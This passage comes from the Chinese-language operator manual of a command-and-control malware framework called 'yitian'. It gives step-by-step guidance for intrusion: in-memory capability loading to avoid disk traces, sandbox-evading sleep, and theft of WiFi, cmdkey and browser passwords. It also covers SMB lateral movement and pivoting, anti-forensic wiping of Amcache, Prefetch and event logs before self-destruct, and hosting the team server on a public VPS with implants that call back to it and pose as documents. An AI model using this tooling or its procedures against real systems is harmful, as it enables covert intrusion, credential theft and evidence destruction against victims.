python -m yitian.server.cli extend <会话ID> net -w      # 现在能 portscan 了
python -m yitian.server.cli extend <会话ID> cred -w     # 现在能抓 WiFi 密码了
python -m yitian.server.cli extend <会话ID> collect -w  # 现在能跑 collect 了

# 干完活卸掉，内存回收
```

原理：能力包是 lzma 压缩的 Python 源码，随任务下发，
植入体在内存里 `lzma.decompress` → `compile` → `exec` → 读 `COMMANDS` 表注册命令。
全程不落盘，磁盘上找不到特征。

`unload` 之后命令从 `Executor.__dict__` 里摘掉，内存也还回去。

## 4.4 反沙箱长休眠

样本被扔进自动沙箱，5 分钟出报告，报告写「无恶意行为」。

做法：勾「命中后长休眠」。

逻辑：启动时检查调试器/虚拟机/沙箱账号/分析工具/可疑父进程/计时加速。
命中则静默挂 6~7 小时（每分钟复查一次，分析工具一关立刻放行）。

- 沙箱报告超时（通常 3~10 分钟），样本被判「无行为」
- 真实机器上用户不会开 IDA 挂调试器，几乎不会命中
- 万一命中（比如用户装了抓包工具），工具一关就放行，不会永久沉默

休眠发生在自动隐藏/自启之前，休眠期间不会建立持久化：
如果机器中途关机，样本就没了。这是刻意的，没确认安全就不落盘。

## 4.5 从一台机器到整个域

按这个顺序走：

```
① 上线（tcp session）
   ↓
② sysinfo + ps
   ↓ 判断：是不是管理员？有没有域？
③ 提权（若需要）
   shell cmd="whoami /priv"     看 SeDebugPrivilege 等
   ↓
④ 摸清环境
   extend <sid> net -w           内网有什么
   extend <sid> cred -w          有没有存着的凭据
   extend <sid> av -w            什么杀软、排除项开了没
   ↓
⑤ 情报收集（落盘成 JSON，方便后续分析）
   collect <sid> -s all
   ↓
⑥ 横向
   spread mode=lan               先扫，看有哪些活机器
   spread mode=smb host=10.0.0.5 user=admin pass=xxx
   ↓
⑦ 子节点上线（relay 传输）
   ↓
⑧ 跳板进内网
   钉住子节点 → 浏览器走 127.0.0.1:1080
```

判断点：

- 第 ③ 步不是必做。`whoami /priv` 显示已是 `High Mandatory Level` 就不用提
- 第 ④ 步的 `cred` 包最容易出成果：WiFi 密码、cmdkey 存的口令、浏览器保存的密码
- 第 ⑥ 步的 `spread smb` 需要已有凭据。没凭据就先做 ④
- 第 ⑦ 步的子节点用 `relay` 传输，不直接连 team server

## 4.6 反取证的时机

不要一上线就清痕迹，清了之后自己也没法回溯。

| 时机 | 做什么 |
|---|---|
| 上线初期 | 什么都不清。先把 `collect` 跑完，把需要的东西拿到手 |
| 操作中 | 正常操作。反取证看护线程会自动清 Prefetch 等易再生痕迹 |
| 收尾 | `selfdestruct`。它会先跑一遍完整反取证，再拆驻留删自身 |

`selfdestruct` 内部顺序：

```
反取证（Amcache/ShimCache/PSReadline/Prefetch/UserAssist/最近文档/事件日志）
   ↓
拆持久化（按 ~/.yj_persist.json 逐条精确回滚）
   ↓
删自身 + 所有隐藏副本
   ↓
退出
```

先删自身再清痕迹的话，痕迹清理的代码已经不在内存里了。顺序不能反。

## 4.7 会话保活与超时判定

服务端每 30 秒巡检一次，`http`/`https`/`dns` 会话超过 180 秒没心跳就判死下线。

- beacon 的 `sleep` 不要超过 150 秒，否则会被误判下线
  （`sleep=120 jitter=20` 是安全上限）
- `tcp` 会话不受此限制（长连接断开立即感知）
- 判死只是标记 `alive=0` 并记日志，不会删数据库记录，
  会话历史还在，重新上线后 `last_seen` 会更新

---


# 第五部分 · 部署到服务器

想让载荷从任何地方都能回连，把 team server 放到公网 VPS 上。

## 5.1 一条命令部署

```powershell
python tools\deploy_srv.py
```

脚本做 7 件事，全部幂等：

1. 环境检查（Python 版本 / CPU / 内存 / 磁盘）
2. 打包 `yitian/` 并 SFTP 上传
3. 解包到 `/opt/yitian`（旧版本自动备份为 `yitian.old`）
4. 写配置 `/root/.yitian/server.json`（复用已有 token，不会每次换密码）
5. 安装 systemd unit 并 `enable`（开机自启）
6. 防火墙放行 18443 / 18080（并清理历史遗留的 8443 / 8080 规则）
7. 重启服务 + 探活 + 从本机验证公网可达

其他用法：

```powershell
python tools\deploy_srv.py --status   # 只看状态，不动任何东西
python tools\deploy_srv.py --logs     # 拉最近 80 行日志
```

## 5.2 端口规划

| 端口 | 用途 | 绑定 | 是否公网 |
|---|---|---|---|
| 18443 | TCP 传输（植入体连这个） | `0.0.0.0` | 是 |
| 18080 | HTTP 传输 | `0.0.0.0` | 是 |
| 5000 | 控制台 + API | `0.0.0.0` | **否**（仅反代网段） |
| 1080 | SOCKS5 跳板 | 本地默认 `127.0.0.1`；部署脚本用 `--socks-bind 0.0.0.0` | 部署后是（强制 RFC 1929 用户名密码认证） |

> 关于 1080：本地直接 `serve --socks 1080` 只绑回环，浏览器走 `127.0.0.1:1080`。
> 线上由 `tools/deploy_srv.py` 的 systemd unit 显式传 `--socks-bind 0.0.0.0`，
> 方便操作员在浏览器/curl 里直接填 `服务器IP:1080` + 账号密码（凭据在
> `server.json` 的 `_socks_user` / `_socks_pass`，首次部署生成后不再变）。
> 想收回公网入口：把 unit 里的 `--socks-bind 0.0.0.0` 改回 `127.0.0.1`、
> 删掉 iptables 的 1080 放行并重新部署，然后走 SSH 隧道。

用 18443 / 18080 而不是 8443 / 8080：8443 是 HTTPS-Alt、8080 是 HTTP-Alt，
这两个是全网扫描器第一批就探的端口，陌生高位端口在扫描日志里反而更不起眼。
改这两个值在 `tools/deploy_srv.py` 的 `TCP_PORT` / `HTTP_PORT`，改完必须重新部署
并重新生成载荷：载荷里的 `Cfg.Port` 是编译期常量。

> 三个端口不要混：
> `22` 是 SSH 登录端口（运维通道，与 C2 无关）；
> `18443` 是载荷回连的 C2 端口；
> `5000` 是控制台端口，只经反代域名 `https://<你的域名>` 访问。

## 5.3 访问控制台

浏览器打开：

```
https://<你的域名>/console
```

控制台不对公网直接暴露。请求链路是：

```
浏览器 --TLS--> Cloudflare --TLS--> 源站 Caddy --明文--> 172.18.0.1:5000
```

Caddy 负责证书签发与续期（Let's Encrypt，HTTP-01 自动完成），yitian
本身不需要配置 `tls_cert` / `tls_key`。

服务端仍绑 `0.0.0.0`，但 iptables 只放行 Caddy 容器那一个地址
（`172.18.0.4/32`）到 5000，公网直连在 `AITRADER_INPUT` 链尾被 DROP。
这个顺序不能改：绑 `127.0.0.1` 会让容器里的 Caddy 连不上（容器内的
回环是它自己），控制台会当场 502。

放行地址由 `deploy_srv.py` 每次部署时从 `docker inspect` 现读，
不写死——容器重建后 IP 会变，写死会在下次重启时静默失效。
不用整个 `172.18.0.0/16`：同网段还挂着别的项目容器，没必要横向暴露。

登录框密码和访问令牌都能填：

| 字段 | 值 |
|---|---|
| 登录密码 | 见部署输出末尾的 `登录密码:` |
| 访问令牌 | 见部署输出末尾的 `API token:` |

密码存在远端 `/root/.yitian/server.json` 的 `api_password`，token 在 `api_token`。
两者等价（密码会先换 token 再用），改哪一个都能登。

登录限速按**真实客户端 IP** 计数：反代场景下从 `CF-Connecting-IP` 取，
只有在 TCP 对端落在可信网段时才采信转发头，公网直连的请求一律用
socket 层源地址。否则任何人加一个假头就能绕过限速。

密码和 token 在部署脚本最后会打印，也可以随时查：

```powershell
python tools\deploy_srv.py --status | Select-String "密码|token"
```

## 5.4 生成指向公网的载荷

### Linux 轨（在服务器上生成）

部署完成后在服务器上生成载荷（这样 build_id 和 token 都写进服务端的库）：

```powershell
ssh -p <YJ_SSH_PORT> root@<YJ_HOST>
cd /opt/yitian
python3 -m yitian.server.cli gen --host <YJ_HOST> --port 18443 --lang linux --name yj_pub
```

产物在 `/root/.yitian/payloads/yj_pub.py`，用 SFTP 拉回来。

### C# 轨

两条路，按场景选：

#### 路 A：在服务器上直接生成（控制台里点一下就行）

服务器是 Linux 也没关系：装好 Mono 后 `mcs` 能产出
`PE32+ for MS Windows (GUI)` 的 exe，双击即运行，与 Windows 上 `csc.exe`
的产物在 CLR 眼里没有区别。装一次即可：

```bash
# 在服务器上（或用 python tools\install_refs.py --remote 从本地代装）
apt-get update && apt-get install -y mono-devel
python3 /opt/yitian/tools/install_refs.py
```

第二步装的是微软官方的 .NET Framework 引用程序集，不能省，原因见下。

装完以后控制台「构建」页选 C# 直接点生成，产物在
`/root/.yitian/payloads/`，勾了「生成后自动下载并删除服务器副本」的话
会直接下载到本机、服务器上不保留。

#### Mono 超集陷阱

Mono 自带的 `mscorlib` 是超集，含一批真 .NET Framework 没有的成员。
最典型的是 `String.Trim(char)`：Mono 有单字符重载，真 Framework 只有
`Trim(params char[])`。`mcs` 选重载时优先精确匹配，于是产出

```
callvirt instance string string::Trim(char)
```

编译期零错误零警告，但这个 IL 拿到 Windows 上跑直接抛

```
MissingMethodException: 找不到方法:"System.String System.String.Trim(Char)"
```

实测表现：`AutoReside()` 一调用就 fatal，载荷永远上不了线。更麻烦的是它在
Linux 上跑 `mono` 完全正常，本地测不出来。

`-sdk:4.0` 拦不住（Mono 的 4.0-api 同样是超集，实测无效）。可靠做法是用
官方引用程序集替换 Mono 的 `mscorlib`：

```
mcs -nostdlib -r:<refs>/mscorlib.dll -r:<refs>/System.dll ...
```

那套 dll 里 `Trim` 只有 `char[]` 重载，超集 API 从源头漏不进来。
`install_refs.py` 干的就是这件事，`cs_builder.py` / `cs_packer.py` 已经
按这个方式拼命令行，不需要手工干预。

#### 路 B：本地跨机构建

想让载荷连远端服务端、但不想在服务器上装 Mono，就在本地编：

> 载荷里内嵌的是服务端公钥（`Cfg.ServerPubB64`），握手用的 PSK 由
> `(server_pub, build_token)` 推导。公钥必须与真正要连的那台服务端的私钥配对。
> 用本地公钥构建的载荷，连远端服务端必然握手失败，这是密码学约束。

跨机构建三步，`build_cs.py` 已经封成一条命令：

```powershell
cd <仓库根目录>
python tools\build_cs.py yjremote `
  remote=<YJ_HOST>:<YJ_SSH_PORT> remote_pwd=<SSH密码> `
  host=<YJ_HOST> port=18443
```

它内部依次做三件事：

| 步骤 | 动作 | 原因 |
|---|---|---|
| 1 | SSH 登录远端，读 `/root/.yitian/server.key`，本地算出公钥 | 私钥只在内存里用一次，不落盘 |
| 2 | 把公钥作为 `server_pub_b64` 传给本地 `cs_builder`，编译 | 载荷内嵌远端公钥，PSK 才对得上 |
| 3 | 拿返回的 `build_id` / `build_token` 调远端 SQLite 登记，`systemctl restart yitian` | 远端 `psk_of()` 查不到这条 build 就握手失败 |

参数：

| 参数 | 含义 | 默认 |
|---|---|---|
| `remote=` | SSH 端点 `host:port`。这是 sshd 端口，不是载荷回连端口 | 不填＝本机构建 |
| `remote_pwd=` | SSH 密码 | 跨机时必填 |
| `remote_user=` | SSH 用户 | `root` |
| `host=` / `port=` | 载荷回连地址，填远端公网 IP | `127.0.0.1` / `18443` |

返回里 `cross_machine: true` 表示走的是跨机流程，此时本地 build 库不写入。
本地库的 PSK 是用本地公钥推的，写进去只会在控制台多一个永远连不上的条目。

验证：

```powershell
python tools\_verify_remote_agent.py 产物路径
```

正常输出 `[ 3s] 远端会话上线` 且 `pwd` 有返回，即整条链路通。

## 5.5 服务运维

```bash
systemctl status yitian      # 状态
systemctl restart yitian     # 重启（改了 Python 代码后必须）
systemctl stop yitian        # 停止
journalctl -u yitian -f      # 实时日志（也可看 /var/log/yitian.log）
```

数据目录：

| 路径 | 内容 |
|---|---|
| `/opt/yitian` | 代码（重新部署会被替换） |
| `/root/.yitian/server.json` | 配置（token / 端口 / 路径） |
| `/root/.yitian/yitian.db` | SQLite 数据库（会话、任务、事件） |
| `/root/.yitian/loot/` | 回收的文件 |
| `/root/.yitian/payloads/` | 生成的载荷 |
| `/var/log/yitian.log` | 运行日志 |

备份只需要 `server.json` 和 `yitian.db`。代码可以从本地重新部署。

## 5.6 端到端自检

部署完想确认链路真通了，跑这个：

```powershell
python tools\verify_deploy.py
```

流程：远端生成载荷 → 拉回本机 → 本机运行 → 等上线 → 下发 `sysinfo` 和 `shell` →
验证结果回传 → 收尾清理。全绿即公网链路正常。

---


# 第六部分 · 故障排查

## 6.1 载荷不上线

| 排查顺序 | 检查什么 | 怎么查 |
|---|---|---|
| 1 | 服务端在跑吗 | `Get-NetTCPConnection -LocalPort 8443 -State Listen` |
| 2 | 回连地址对吗 | 载荷在别的机器上却填了 `127.0.0.1` → 必然连不上 |
| 3 | 端口通吗 | `Test-NetConnection 目标IP -Port 8443` |
| 4 | 防火墙拦了吗 | 服务端机器：`New-NetFirewallRule -DisplayName Yitian -Direction Inbound -LocalPort 8443 -Protocol TCP -Action Allow` |
| 5 | 载荷被杀了没 | 看目标机进程列表里有没有那个名字 |
| 6 | 反沙箱拦了吗 | 构建时不勾「命中后长休眠」，重新生成一个试 |
| 7 | 服务端日志有东西吗 | 看 `_srv.log` 有没有握手失败记录 |

最快的排除法：用 `--debug` 生成一个载荷，双击后它会带控制台窗口，
直接看到卡在哪一步。

```powershell
python -m yitian.server.cli gen --host 127.0.0.1 --lang cs --debug --console --name dbg
```

## 6.2 上线了但命令超时

| 原因 | 判断 | 解决 |
|---|---|---|
| 传输类型不对 | 会话标 `http` 却想做交互操作 | HTTP 是轮询，等 sleep 秒才有结果 |
| 会话已死但没刷新 | 左侧还显示绿 | 点「刷新」 |
| 两个会话抢同一 build_id | 有两条记录，一条永远超时 | 1.0.1 起带 `host_uid` 的载荷已不会这样；老载荷重新生成 |
| 植入体卡在长命令里 | 上一条命令还没返回 | 等，或 `kill` 重来 |

## 6.3 文件下载回来是 0 字节 / 乱码

| 现象 | 原因 | 解决 |
|---|---|---|
| 0 字节 | 路径不对，文件不存在 | 先用 `ls` 确认 |
| 乱码 | 二进制文件被当文本处理 | `download` 走 base64，落地即原文件 |
| 只有几十字节 | 下载了快捷方式（.lnk）而不是目标 | 看真实路径 |

## 6.4 跳板连不上

| 检查 | 命令 |
|---|---|
| 服务端带 `--socks 1080` 了吗 | 启动命令里有没有这个参数 |
| 会话是 `tcp` 吗 | HTTP/DNS 不支持 |
| 本机 1080 在监听吗 | `Get-NetTCPConnection -LocalPort 1080 -State Listen` |
| 链路真的通吗 | 跳板页点「测试链路」，看返回的 `detail` |
| 是不是在 ping | ping 不走 SOCKS，用 `curl` 测 |

## 6.5 控制台打不开 / 一直转圈

| 现象 | 原因 | 解决 |
|---|---|---|
| 页面空白 | 浏览器缓存了旧版 | `Ctrl+F5` 强制刷新 |
| 一直转圈 | API 没响应 | 看服务端窗口有没有报错 |
| 登录失败 | token 不对 | 重新查 token（见 1.2） |
| `404` | 地址错了 | 是 `/console` 不是 `/` |

## 6.6 部署后服务起不来

```bash
systemctl status yitian           # 失败原因
journalctl -u yitian -n 50        # 详细日志
ss -lntp | grep 8443              # 端口被占了吗
```

常见原因：

| 原因 | 表现 | 解决 |
|---|---|---|
| 端口被占 | `Address already in use` | 换端口，或杀掉占用进程 |
| Python 版本太老 | `SyntaxError` | 需要 3.8+ |
| 配置 JSON 语法错 | `json.decoder.JSONDecodeError` | 检查 `/root/.yitian/server.json` |
| 权限不对 | `Permission denied` | `chmod 700 /root/.yitian` |

---


# 第七部分 · 原理

## 7.1 协议栈

```
┌─────────────────────────────────────────┐
│ 应用层   信封 {"t":类型,"id":任务号,"b":负载}  │
├─────────────────────────────────────────┤
│ 加密层   ChaCha20-Poly1305 AEAD          │
│          每条消息独立 nonce，防重放         │
├─────────────────────────────────────────┤
│ 密钥层   X25519 两重 DH + PSK 绑定 HKDF    │
│          每次连接重新协商，前向保密          │
├─────────────────────────────────────────┤
│ 分帧层   长度前缀 + FrameReader            │
│          处理粘包/半包                    │
├─────────────────────────────────────────┤
│ 传输层   TCP / HTTP / HTTPS / DNS / relay │
└─────────────────────────────────────────┘
```

握手是两重 DH 加一层 PSK 绑定：

- 第一重 EE：客户端临时密钥 × 服务端临时密钥，给出前向保密
- 第二重 ES：客户端临时密钥 × 服务端静态密钥，绑定到这台服务端
- ACK 里带 `HMAC(psk, transcript)`，植入体据此确认对面是真服务端
- 会话密钥的 IKM 是 `e1 ‖ e2 ‖ psk`，psk 必须参与 KDF

最后一条是 v2 修的缺口。v1 的 `ikm = e1 ‖ e2` 两项都是公开信息：
`build_id` 在 HELLO 里明文，`e1` 用的服务端临时公钥在 ACK 里，
`e2` 用的服务端静态公钥本来就分发给每个载荷。抓到一次 HELLO 的人可以
自己算出一份同款密钥材料，而服务端接受 HELLO 的条件只是 build_id 已登记，
于是能冒充植入体、顶替在线会话的 `channel`、注入任务、伪造结果。
psk 拌进 IKM 后，没有 `build_token` 算不出会话密钥。

不用 TLS 的原因：ClientHello 指纹特征太强，且需要证书（自签被拦，真证书要域名）。
自研协议跑在 TLS 之下，流量特征就是随机字节；配合 HTTP 传输才有正常网页流量的外形。

### HELLO 的两种长度

`HELLO` 尾部是 `build_id`，1.0.1 起再追加 `host_uid`，所以有两种长度：

| 版本 | 长度 | 结构 |
|---|---|---|
| v2 | 67 | `MAGIC(2) \| ver(1) \| c_eph_pub(32) \| c_nonce(16) \| build_id(16)` |
| v3 | 83 | 同上 + `host_uid(16)` |

服务端先读 3 字节，看第 3 字节的版本号决定后面还要读多少，所以两种载荷
可以混跑。`ACK` 长度不变（83），但里面的版本号回显 `HELLO` 的版本，
植入体据此知道该用哪份 transcript 校验 `HMAC`——写死 `v2` 会让 v3 载荷
验签失败，而这个失败看起来和「PSK 不对」一模一样，很难查。

`host_uid` 必须放在握手层，不能挪到 `REGISTER`。TCP 的会话复用决策发生在
握手之后、`REGISTER` 之前：同 NAT 两台机器 IP 相同，第二条连接进来时
服务端还没看到 `REGISTER`，只能按 IP 判成同一台，把第一台的 `channel`
顶掉。等 `REGISTER` 带着 `host_uid` 到了，第一台已经掉线了，救不回来。

## 7.2 会话 ID 确定性派生

HTTP 轮询模式下，植入体第一次请求时服务端还没有握手状态，不知道它是谁。

做法：确定性派生，三档按信息量递进。

| 档 | 派生式 | 什么时候用 |
|---|---|---|
| 1 | `SHA256("yj-sid" \| build_id)[:16]` | 只有 `build_id`，最老的路子 |
| 2 | `SHA256("yj-sid2" \| build_id \| ip)[:16]` | 有 `build_id` 和 IP，同 build 不同机器能分开 |
| 3 | `SHA256("yj-sid3" \| build_id \| host_uid)[:16]` | 有 `host_uid`，1.0.1 起 HTTP / DNS 的 v3 载荷握手与建会话都用这一档 |

三档的好处是：

- 服务端重启后，同一份载荷重连还是同一个会话 ID
- 多个 HTTP 请求并发到达时不会创建多个会话
- 植入体自己在请求头里带 `X-Yj-Session`，服务端可以直接索引
- 同一出口 IP 后面几台机器（NAT、公司网关、云主机跳板）能各自分开，
  第 2 档在这种情况下会撞

`host_uid` 为空时自动退回第 1 档（rekey 时退回第 2 档），
所以 1.0.0 的老载荷不需要改。v3 的 HTTP 客户端在握手后把 `sid3` 放进
`X-Yj-Session`，DNS 客户端把它当查询名前缀；服务端握手时按同一规则
派生会话 id（`listeners.py` 的 HTTP / DNS 握手分支），三处必须一致。

## 7.3 任务状态机

```
0 待发 ──► 1 已发 ──► 2 完成
              │
              └──► 3 失败
```

内部约定：植入体上报 `status=0` 表示执行完毕，
服务端 `core._on_result` 落库时做 `finish_task(tid, status if status else 2)`，
0 被转成 2。所以数据库和控制台里看到的是 2。

这样处理是为了让完成与未发送在库里能区分开。

## 7.4 服务端零依赖的代价

| 方案 | 优点 | 缺点 |
|---|---|---|
| FastAPI / Flask | 开发快 | 目标机 / VPS 要装一堆包，部署易失败 |
| PostgreSQL | 功能强 | 要运维数据库 |
| 纯标准库 + SQLite | 拷过去就能跑，零依赖 | 单机上限（对 C2 场景足够） |

代价是手写了 HTTP 服务、WebSocket、SOCKS5、msgpack 编解码、密码学原语。
换来的是 `tar` 一个目录扔到任何有 Python 3.8 的机器上，`systemctl start` 就完事。

## 7.5 项目结构

```
yitian/
├── common/
│   ├── purecrypto.py       x25519 / ChaCha20 / Poly1305 / AEAD / HKDF
│   ├── protocol_gen.py     【自动生成】协议常量（来自 spec/protocol.json，勿手改）
│   ├── codec.py            mini-msgpack（自研，支持 bytes）
│   ├── protocol.py         分帧 / SecureChannel / 握手 / 信封
│   └── config.py           Config / BuildSpec
├── server/
│   ├── core.py             TeamServer：消息分派 / 任务队列 / 发送封装
│   ├── registry.py         Session / Registry（内存态 + 事件订阅）
│   ├── store.py            SQLite（WAL）：builds / bootstrap_tokens / sessions / tasks / events
│   ├── listeners.py        Tcp / Http / Dns / Relay 四种监听器
│   ├── api/                REST + WebSocket + SOCKS5（1.0.3 拆包）
│   │   ├── operator.py     OperatorAPI：生命周期 / Handler / 鉴权分发 / WS 广播
│   │   ├── access.py       请求级访问日志 + 管理面审计（AccessLogMixin，1.0.4）
│   │   ├── router.py       _route：按路径分发给各领域路由组
│   │   ├── routes_*.py     core / tasks / builds / bootstrap / term / xfer / update / files / env / v2 十组路由
│   │   ├── shares.py       旧 /dl 普通下载票据 + 延迟删除（ShareMixin）
│   │   ├── ratelimit.py    登录限速 + 真实客户端 IP（LoginRateLimitMixin）
│   │   ├── socks.py        SOCKS5 跳板（SocksServer / SocksStream）
│   │   └── common.py / websocket.py / httpd.py
│   ├── bootstrap.py        构建模板 / token 生命周期 / 现构建（新增）
│   ├── term.py             交互式终端管理器 / 回放环 / 事件发布（新增）
│   ├── xfer.py             分块传输管理器（get/put/gzip/ack/续传）
│   ├── updates.py          热更新 manifest 签名 / /u 票据 / 状态跟踪
│   ├── adaptive.py         环境画像分类 / 对抗建议 / REGISTER_ACK ops_plan
│   ├── hotupdate.py        Python 自身热更新（验签下载 / 原子替换 / 重启）
│   ├── ../android/java/yj/Updater.java  Android 热更新（验签 / 下载或带内分块 / PackageInstaller）
│   ├── cs_builder.py       C# 轨植入体生成（调 csc.exe / mcs）
│   ├── cs_packer.py        C# 产物加壳（Deflate + ChaCha20 + 随机化 stub）
│   ├── cs/                 C# 源码（编译进 exe；Generated/YjProtoGen.cs 为协议常量生成物）
│   ├── linux_builder.py    Linux 轨：单 .py，curl|python3 一行命令
│   ├── android_builder.py  APK 生成
│   ├── plugins.py          7 个运行时能力包
│   ├── delivery.py         19 种投递形态生成
│   ├── bait.py             投递伪装（20 种文档图标 + 隐藏目录 + lnk）
│   ├── lnk.py              手写 MS-SHLLINK
│   ├── transfer.py         文件传输 / loot 管理
│   ├── logs.py             结构化 JSON 日志 + 独立审计日志 + 全局脱敏（1.0.4）
│   ├── errors.py           稳定错误码 ErrorCode + classify_error（1.0.4）
│   ├── cli.py              命令行入口
│   └── console.html        Web 控制台（单文件，无外部依赖）
├── implant/
│   ├── term.py             交互式终端（POSIX PTY / Windows 管道回退，新增）
│   ├── xfer.py             分块传输（get/put/gzip/chunk/ack/resume）
│   ├── agent.py            植入体：4 种传输 + Executor + 主循环
│   └── ops.py              自运维：持久化 / 隐藏迁移 / 自毁 / 传播
spec/                       协议单一事实来源 protocol.json + 黄金向量 test_vectors.json
tests/                      48 个测试套件
tools/                      运维与调试脚本
tools/codegen/              gen_protocol.py：读 spec 生成三端协议常量（--check 给 CI）
tools/lock_deps.py          依赖锁文件生成（requirements*.lock，--check 校验）
tools/quality_gate.py       圈复杂度/大文件棘轮门禁（基线 tools/quality_baseline.json）
tools/local/                个人工作流/一次性脚本（.gitignore 忽略，只留本机；约定见 CONTRIBUTING.md）
```

## 7.6 tools/ 里的脚本

| 脚本 | 用途 |
|---|---|
| `deploy_srv.py` | 部署到远程服务器（幂等） |
| `verify_deploy.py` | 部署后端到端自检 |
| `build_cs.py` | C# 载荷构建；`remote=` 参数走跨机构建 |
| `install_refs.py` | 在服务器上装 C# 编译依赖（mono / csc） |
| `audit.py` / `xaudit.py` | 静态审计 |
| `chk.py` | 控制台内联 JS 语法检查 + 重复函数 / 缺失 id 检查 |
| `_env.py` | 环境变量读取（`need()` / `opt()`），漏填即 `SystemExit(2)` |
| `_tri_check.py` | 三方一致性校验（本地 / GitHub / 服务器） |
| `_tri_console.py` | `console.html` 三方一致性校验 |
| `_publish_audit.py` | 发布前跟踪文件敏感串扫描 |
| `secret_scan.py` | 敏感串 + 临时路径门禁（`--tracked` 给 CI，`--staged` 给 pre-commit；不回溯历史） |
| `codegen/gen_protocol.py` | 协议 SSOT 代码生成：spec/protocol.json → Python / C# / Java 常量 + 测试向量；`--check` 校验同步 |
| `lock_deps.py` | 依赖锁生成：requirements.in / requirements-dev.in → 带哈希的 requirements.lock / requirements-dev.lock；`--check` 校验 |
| `quality_gate.py` | 质量棘轮：函数圈复杂度 ≤20、文件 ≤500 行，超限存量进 baseline，禁止新增/增长 |

> `_env.py` / `_tri_check.py` / `_tri_console.py` 等带下划线的脚本是正式链路依赖，
> 不要按前缀当成临时脚本。个人开发流与一次性排障脚本已移到 `tools/local/`
>（已加入 `.gitignore`，只留本机），完整分类与理由见
> [CONTRIBUTING.md](../CONTRIBUTING.md)。提交前门禁见 `.pre-commit-config.yaml`。

---

## 7.7 加密后端（1.0.2）

线格式始终是 RFC 7748 X25519 + RFC 8439 ChaCha20-Poly1305 + RFC 5869 HKDF。
`purecrypto.py` 的纯 Python 实现是零依赖兜底；装了 `cryptography`（OpenSSL）时，
模块导入会自动把 X25519 与 AEAD 切到标准库实现，密钥派生本来就用
`hashlib` / `hmac`。两者逐字节一致（`tests/test_crypto_backend.py` 随机对照），
所以装了库的服务端与没装库的载荷可以混跑，**没有协议版本变更**。

| 环境变量 `YJ_CRYPTO_BACKEND` | 行为 |
|---|---|
| `auto`（默认） | 有 `cryptography` 就启用标准后端，否则退回纯实现 |
| `pure` | 强制纯 Python（对照/排障） |
| `standard` | 强制标准后端，缺库启动即报错（生产推荐） |

启动日志的 `[*] 加密后端:` 一行会打印当前生效的后端。

> 1.0.2 只完成了 Python 侧（服务端 + Linux 轨在装了 cryptography 的目标机上）。
> C# 轨仍以 .NET Framework 4.0 为目标，平台 BCL 没有 AesGcm / ChaCha20Poly1305；
> Android 轨仍自带 RFC 8439 实现。三端切换标准原语需要先做协议套件协商
> （路线 B），设计记录见 [docs/architecture.md](architecture.md)。

---

## 7.8 协议常量 SSOT（1.0.3）

协议里所有会同时出现在三端的常量，唯一事实来源是 `spec/protocol.json`：
魔数、协议版本（v2/v3）、HELLO/ACK 长度、帧上限、HKDF/PSK 信息串、会话 ID
前缀、host_uid 前缀与 `yj-huid`、AAD 方向字节、消息类型 `MSG_*`、任务状态
`TASK_*`、回放/乱序窗口。

```powershell
python tools\codegen\gen_protocol.py          # 修改 spec 后重新生成
python tools\codegen\gen_protocol.py --check  # CI/测试用：只校验不落盘
```

生成物（均带 `DO NOT EDIT - GENERATED ...` 头，不要手改）：

| 文件 | 消费者 |
|---|---|
| `yitian/common/protocol_gen.py` | `protocol.py` 的 `PROTO_VERSION / MAGIC / MAX_FRAME / MSG_* / TASK_* / HELLO_LEN_*` 等全部别名到它 |
| `yitian/server/cs/Generated/YjProtoGen.cs` | `YjProto.cs`（SecureChannel / Proto 常量）、`YjAgent.cs`（host_uid 前缀）；`cs_builder.py` 编译清单已包含 |
| `yitian/android/java/yj/ProtoGen.java` | `Proto.java` 常量、`Recon.java`（host_uid 前缀） |
| `spec/test_vectors.json` | `tests/test_protocol_ssot.py` 校验 sid/sid2/sid3、PSK、frame 与三端生成文件同步；CI 里另有 javac 编译检查 |

改协议常量的流程：只改 `spec/protocol.json` → 跑生成器 → 跑 `tests\test_protocol_ssot.py`
与 `tests\test_cs_build.py` → 提交（生成文件一起入库）。`gen_protocol.py --check` 已接入
GitHub Actions，手改生成文件或漏跑生成器会直接拦下。

---

## 7.9 结构化日志 / 审计 / 错误码（1.0.4）

启动期的 `print("[*] ...")` 行保持原样（部署验收依赖 `加密后端` 等关键词）；
运行期另走两条 JSON Lines 通道，默认写入数据目录的 `logs/`：

| 文件 | 内容 | 字段 |
|---|---|---|
| `logs/server.jsonl` | 访问日志、连接拒绝告警、内部错误 | `ts / level / logger / event_type / message / trace_id / session_id / duration_ms` + 扩展（`http.access` 带 method/path/status/source_ip；`conn.rejected` 带 component/cap） |
| `logs/audit.log` | 管理面操作审计 | `ts / actor / source_ip / action / target / result / trace_id / detail` |

- 审计动作：`auth.login`、`task.create`、`task.extend`、`build.create`、`file.pull/push/grab/upload/share`、`intel.collect`、`deliver.create`、`pivot.set`、`session.remove`、`loot.delete`、`payload.delete`、`bait.delete`、`share.download`。
- 全局脱敏：`mask_text` 处理 `token=` / `password=` / `secret=` / `authorization` / `cookie` 键值、`Bearer ...`、GitHub PAT、私钥块；启动时把 `api_token` / `api_password` / `_socks_pass` 登记为字面量密钥，Formatter 输出前统一替换为 `***`。
- 两个文件均按 5MB × 3 轮转，权限 600（POSIX；systemd `UMask=0077` 兜底）。`log_dir` 可改目录，`log_stdout` / `YJ_LOG_STDOUT=1` 可同时输出 JSON 到 stdout。
- 错误响应兼容：保留旧 `{"error": "..."}`，新增稳定 `error_code`（`yitian/server/errors.py` 的 `ErrorCode`）与 `trace_id`，响应头带 `X-Trace-Id`；`trace_id` 同时出现在对应 `http.access`、审计记录与 500 异常日志里。常见错误码：`ERR_AUTH_REQUIRED` / `ERR_AUTH_INVALID` / `ERR_AUTH_LOCKED` / `ERR_NOT_FOUND` / `ERR_PATH_FORBIDDEN` / `ERR_BODY_INVALID` / `ERR_BODY_TOO_LARGE` / `ERR_METHOD_NOT_ALLOWED` / `ERR_INTERNAL`。

> 未调用 `configure_logging` 时（测试直接构造 TeamServer）logger 挂 NullHandler 不落盘、审计为 no-op；`cli serve` 启动时自动初始化并打印 `[*] 结构化日志: ...` 行。

CI 门禁（1.0.5）：Ubuntu 3.10 / 3.12（`standard`，3.12 带覆盖率门禁 `--fail-under=40` 并上传 `coverage.xml`）、独立 `pure fallback` job（`YJ_CRYPTO_BACKEND=pure` 全量套件）、`quality gates` job（lock/secret/quality_gate/SSOT/compileall）、Windows `csc.exe` 构建 + C# 向量对拍；依赖统一从 `requirements-dev.lock` 以 `--require-hashes` 安装。

---

## 7.11 协议 v4 标准密码套件（1.0.6）

